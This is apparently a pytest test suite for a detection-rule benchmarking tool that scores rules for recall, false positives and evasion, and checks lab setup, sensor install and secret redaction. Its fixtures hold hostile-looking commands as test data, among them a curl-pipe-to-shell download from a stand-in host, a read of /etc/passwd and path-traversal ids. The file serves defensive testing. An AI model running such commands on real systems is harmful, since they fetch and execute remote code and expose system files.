from __future__ import annotations

import json
import sys

import pytest
from conftest import FAKE_AID, FAKE_CID, REPO, FakeRunner

from detbench.errors import ConfigError, DriverError, RuleError, SensorError, StateError
from detbench.models import LabInstance, LabProfile, LabStatus, SensorConfig, TelemetryConfig, TelemetryEvent
from detbench.procs import CommandResult
from detbench.state import StateStore, new_lab_id

VM_ENV = {"DETBENCH_VM_USER": "admin", "DETBENCH_VM_PASSWORD": "guest-password"}

SUITE = """
name: demo
profile: local-mock
rule_inline:
  title: Demo
  logsource: {product: linux, category: process_creation}
  detection:
    sel: {Image|endswith: /curl}
    filter: {CommandLine|contains: status.example}
    condition: sel and not filter
true_positives:
  - {name: hit, command: curl http://a.example}
  - {name: miss, command: fetch http://a.example}
false_positives:
  - {name: quiet, command: curl http://status.example}
  - {name: noisy, command: curl http://b.example}
evasion_mutations:
  - {name: caught, command: /opt/curl http://a.example}
  - {name: gap, command: wget http://a.example}
"""


def docker_runner() -> FakeRunner:
    fake = FakeRunner()
    fake.on("docker inspect", CommandResult(0, "true\n")).on("wc -l", CommandResult(0, "0\n"))
    return fake.on("id -un", CommandResult(0, "lab-host\nroot\n"))


class TestRunner:
    def test_scorecard(self, make_workbench):
        workbench = make_workbench()
        report = workbench.verify(suite_yaml=SUITE)
        assert (report.tp_passed, report.tp_total, report.recall) == (1, 2, 0.5)
        assert (report.fp_passed, report.fp_total, report.fp_rate) == (1, 2, 0.5)
        assert (report.evasion_caught, report.evasion_total, report.evasion_survival) == (1, 2, 0.5)
        assert (report.passed, report.verdict, report.simulated) == (False, "fail", True)
        cases = {case.name: case for case in report.cases}
        assert cases["hit"].matched_events[0].image == "/usr/bin/curl"
        assert "sel: no match" in cases["miss"].feedback
        assert cases["miss"].missed_events[-1].command_line == "fetch http://a.example"
        assert "benign" in cases["noisy"].feedback
        assert "curl http://b.example" in cases["noisy"].feedback
        assert cases["noisy"].matched_events
        assert not cases["gap"].passed

    def test_the_lab_is_removed_and_the_events_stay(self, make_workbench):
        workbench = make_workbench()
        report = workbench.verify(suite_yaml=SUITE)
        assert workbench.status() == []
        assert not report.lab_kept
        assert workbench.telemetry(report.lab_id)

    def test_keep_lab_and_reuse_it(self, make_workbench):
        workbench = make_workbench()
        report = workbench.verify(suite_yaml=SUITE, keep_lab=True)
        assert [lab.lab_id for lab in workbench.status()] == [report.lab_id]
        again = workbench.verify(suite_yaml=SUITE, lab_id=report.lab_id)
        assert again.lab_id == report.lab_id
        assert len(workbench.status()) == 1

    def test_events_do_not_bleed_between_cases(self, make_workbench):
        report = make_workbench().verify(suite_yaml=SUITE)
        assert len({case.correlation_id for case in report.cases}) == len(report.cases)
        for case in report.cases:
            for event in case.matched_events + case.missed_events:
                assert event.correlation_id == case.correlation_id

    def test_gaps_alone_still_pass(self, make_workbench):
        text = SUITE.replace("  - {name: miss, command: fetch http://a.example}\n", "")
        text = text.replace("  - {name: noisy, command: curl http://b.example}\n", "")
        report = make_workbench().verify(suite_yaml=text)
        assert (report.passed, report.verdict) == (True, "pass-with-evasion-gaps")

    def test_a_bad_rule_fails_before_a_lab_starts(self, make_workbench):
        workbench = make_workbench()
        with pytest.raises(RuleError):
            workbench.verify(suite_yaml=SUITE.replace("sel and not filter", "sel and typo"))
        assert not workbench.store.logs_dir.exists()

    def test_simulated_labs_cannot_feed_a_siem(self, make_workbench):
        profile = LabProfile(name="remote", telemetry=TelemetryConfig(kind="logscale"))
        env = {"LOGSCALE_URL": "https://a.example", "LOGSCALE_TOKEN": "token-value"}
        workbench = make_workbench(profile, env=env)
        native = "name: n\nrule_inline: ImageFileName=/a/\ntrue_positives: [{name: a, command: id}]\n"
        with pytest.raises(ConfigError, match="simulated lab sends nothing"):
            workbench.verify(suite_yaml=native, profile_name="remote")
        assert workbench.status() == []

    def test_a_missing_program_is_flagged(self, make_workbench):
        fake = docker_runner().on("sh -c curl", CommandResult(127, "", "sh: 1: curl: not found"))
        report = make_workbench(runner=fake).verify(suite_yaml=SUITE, profile_name="docker-linux")
        hit = report.cases[0]
        assert hit.passed and not hit.simulated
        assert "curl: not found" in hit.warnings[0]

    def test_a_case_that_cannot_run_never_passes(self, make_workbench):
        gone = CommandResult(1, "", "Error response from daemon: No such container: x")
        fake = docker_runner().on("sh -c curl http://status.example", gone)
        report = make_workbench(runner=fake).verify(suite_yaml=SUITE, profile_name="docker-linux")
        quiet = next(case for case in report.cases if case.name == "quiet")
        assert not quiet.passed
        assert "No such container" in quiet.error

    def test_the_lab_is_removed_when_the_run_breaks(self, make_workbench, monkeypatch):
        workbench = make_workbench()

        def interrupt(*args, **kwargs):
            raise KeyboardInterrupt

        monkeypatch.setattr("detbench.manager.LabManager.exec", interrupt)
        with pytest.raises(KeyboardInterrupt):
            workbench.verify(suite_yaml=SUITE)
        assert workbench.status() == []

    def test_a_match_on_the_harness_shell_alone_is_flagged(self, make_workbench):
        text = SUITE.replace("{Image|endswith: /curl}", "{CommandLine|contains: 'sh -c curl'}")
        report = make_workbench().verify(suite_yaml=text)
        assert "matched only the shell that detbench uses" in report.cases[0].warnings[0]

    @pytest.mark.skipif(sys.platform == "win32", reason="runs a POSIX shell")
    def test_real_commands_end_to_end(self, make_workbench, execute_profile):
        text = """
name: real
rule_inline:
  title: Reads passwd
  logsource: {product: linux, category: process_creation}
  detection: {sel: {CommandLine|contains: /etc/passwd}, condition: sel}
true_positives: [{name: read, command: cat /etc/passwd}]
false_positives: [{name: other, command: ls /}]
"""
        report = make_workbench(execute_profile).verify(suite_yaml=text, profile_name="local-exec")
        assert (report.verdict, report.simulated, report.evasion_survival) == ("pass", False, None)
        assert [case.exit_code for case in report.cases] == [0, 0]

    @pytest.mark.parametrize(
        "text",
        [
            "name: x\ntrue_positives: [{name: a, command: b}]\n",
            "name: x\nrule_path: a\nrule_inline: b\ntrue_positives: [{name: a, command: b}]\n",
            "name: x\nrule_inline: b\n",
            "name: x\nrule_inline: b\ntypo: 1\ntrue_positives: [{name: a, command: b}]\n",
        ],
    )
    def test_bad_suites(self, make_workbench, text):
        with pytest.raises(ConfigError, match="suite is not valid"):
            make_workbench().verify(suite_yaml=text)


@pytest.mark.parametrize(
    ("suite", "gap"),
    [("linux_curl_pipe_sh", "download first and run later"), ("windows_encoded_powershell", "renamed binary")],
)
def test_example_suites(make_workbench, suite, gap):
    report = make_workbench().verify(REPO / "examples" / "suites" / f"{suite}.detbench.yaml")
    assert report.verdict == "pass-with-evasion-gaps"
    assert [case.name for case in report.cases if not case.passed] == [gap]
    assert [case.warnings for case in report.cases if case.warnings] == []


class TestLabLifecycle:
    def test_baseline_exists_after_up(self, make_workbench):
        workbench = make_workbench()
        lab = workbench.up("local-mock")
        assert lab.status is LabStatus.running
        assert lab.metadata["snapshots"] == ["baseline"]
        workbench.revert(lab.lab_id)
        assert workbench.nuke(lab.lab_id).cleanup_ok
        assert workbench.status() == []

    def test_a_failed_start_leaves_nothing_behind(self, make_workbench):
        fake = docker_runner().on("docker run", CommandResult(1, "", "no such image"))
        workbench = make_workbench(runner=fake)
        with pytest.raises(DriverError, match="no such image"):
            workbench.up("docker-linux")
        assert workbench.status() == []
        assert any(line.startswith("docker rm -f") for line in fake.lines())

    def test_a_failed_nuke_keeps_the_record(self, make_workbench):
        fake = docker_runner()
        workbench = make_workbench(runner=fake)
        lab = workbench.up("docker-linux")
        fake.on("docker rm", CommandResult(1, "", "device busy"))
        with pytest.raises(DriverError, match="device busy"):
            workbench.nuke(lab.lab_id)
        assert workbench.status()[0].status is LabStatus.error
        fake.on("docker rm", CommandResult(0))
        workbench.nuke(lab.lab_id)
        assert workbench.status() == []

    def test_one_hyperv_vm_hosts_one_lab(self, make_workbench):
        fake = FakeRunner().on("ready", CommandResult(0, "ready\n"))
        fake.on("Test-Path", CommandResult(0, "0\n"))
        workbench = make_workbench(LabProfile(name="win", os="windows", driver="hyperv"), env=VM_ENV, runner=fake)
        lab = workbench.up("win")
        with pytest.raises(ConfigError, match="in use by"):
            workbench.up("win")
        workbench.nuke(lab.lab_id)
        workbench.up("win")


class TestSensorInstall:
    def falcon(self, tmp_path) -> LabProfile:
        (tmp_path / "falcon.deb").write_text("package")
        sensor = SensorConfig(kind="crowdstrike-falcon", installer_path="falcon.deb")
        return LabProfile(name="falcon", driver="lima", sensor=sensor)

    def runner(self, health: list[CommandResult]) -> FakeRunner:
        answers = iter(health)
        last = health[-1]
        fake = FakeRunner().on("id -un", CommandResult(0, "lab-host\nroot\n"))
        return fake.on("falconctl -g", lambda call: next(answers, last))

    def test_install_then_wait_until_healthy(self, make_workbench, tmp_path):
        bad, good = CommandResult(1, "", "not running"), CommandResult(0, f'aid="{FAKE_AID}".')
        fake = self.runner([bad, bad, good])
        workbench = make_workbench(self.falcon(tmp_path), env={"FALCON_CID": FAKE_CID}, runner=fake)
        lab = workbench.up("falcon")
        assert lab.sensor_host_id == FAKE_AID
        assert lab.metadata["sensor_installed_by_detbench"]
        assert any(line.startswith("limactl copy") for line in fake.lines())
        assert not any(FAKE_CID in line for line in fake.lines())
        assert FAKE_CID not in workbench.store.state_file.read_text()
        result = workbench.nuke(lab.lab_id)
        assert not result.cleanup_ok
        assert "FALCON_CLIENT_ID" in result.messages[0]

    def test_a_sensor_in_the_image_is_reused(self, make_workbench, tmp_path):
        fake = self.runner([CommandResult(0, f'aid="{FAKE_AID}".')])
        workbench = make_workbench(self.falcon(tmp_path), runner=fake)
        lab = workbench.up("falcon")
        assert "sensor_installed_by_detbench" not in lab.metadata
        assert not any("limactl copy" in line for line in fake.lines())
        assert workbench.nuke(lab.lab_id).cleanup_ok

    def test_a_failed_install_hides_the_cid_and_removes_the_lab(self, make_workbench, tmp_path):
        fake = self.runner([CommandResult(1)])
        fake.on("--cid=", CommandResult(1, "", f"bad option --cid={FAKE_CID}"))
        workbench = make_workbench(self.falcon(tmp_path), env={"FALCON_CID": FAKE_CID}, runner=fake)
        with pytest.raises(SensorError) as caught:
            workbench.up("falcon")
        assert FAKE_CID not in caught.value.message
        assert "[redacted:FALCON_CID]" in caught.value.message
        assert workbench.status() == []


def test_secrets_never_reach_the_event_log(make_workbench):
    workbench = make_workbench(env={"FALCON_CID": FAKE_CID, "LOGSCALE_TOKEN": "super-secret-token"})
    lab = workbench.up()
    result = workbench.exec(lab.lab_id, f"falconctl -s --cid={FAKE_CID} && curl -H super-secret-token http://a")
    log = workbench.store.log_path(lab.lab_id).read_text()
    for secret in (FAKE_CID, "super-secret-token"):
        assert secret not in log
        assert secret not in result.model_dump_json()
    assert "[redacted:FALCON_CID]" in log


def test_telemetry_can_be_filtered_by_a_rule(make_workbench):
    workbench = make_workbench()
    lab = workbench.up()
    workbench.exec(lab.lab_id, "sh -c 'curl http://a.example/x | sh'")
    workbench.exec(lab.lab_id, "ls /tmp")
    rule = REPO / "examples" / "rules" / "linux_curl_pipe_sh.yml"
    matched = workbench.telemetry(lab.lab_id, rule)
    assert 0 < len(matched) < len(workbench.telemetry(lab.lab_id))
    with pytest.raises(StateError, match="no active lab"):
        workbench.telemetry(new_lab_id())


class TestState:
    def test_round_trip(self, tmp_path):
        store = StateStore(tmp_path / "state")
        assert store.list() == []
        lab = LabInstance(lab_id=new_lab_id(), profile_name="p", driver="docker", os="linux")
        store.save(lab)
        assert StateStore(tmp_path / "state").get(lab.lab_id) == lab
        store.append_events(lab.lab_id, [TelemetryEvent(image="/a/b"), TelemetryEvent(dest_port=1)])
        assert [event.process_name for event in store.read_events(lab.lab_id)] == ["b", None]
        store.remove(lab.lab_id)
        assert store.list() == []

    @pytest.mark.parametrize("lab_id", ["", "../../etc", "lab-xyz", "lab-0123456789\n", "lab-0123456789/.."])
    def test_bad_ids_never_become_paths(self, tmp_path, lab_id):
        store = StateStore(tmp_path)
        for call in (store.get, store.log_path, store.remove):
            with pytest.raises(StateError, match="invalid lab id"):
                call(lab_id)

    def test_a_broken_state_file_is_reported(self, tmp_path):
        (tmp_path / "state.json").write_text("{")
        with pytest.raises(StateError, match="not readable"):
            StateStore(tmp_path).list()

    def test_the_file_is_plain_json(self, tmp_path):
        store = StateStore(tmp_path)
        store.save(LabInstance(lab_id="lab-0123456789", profile_name="p", driver="docker", os="linux"))
        assert json.loads(store.state_file.read_text())["labs"]["lab-0123456789"]["driver"] == "docker"
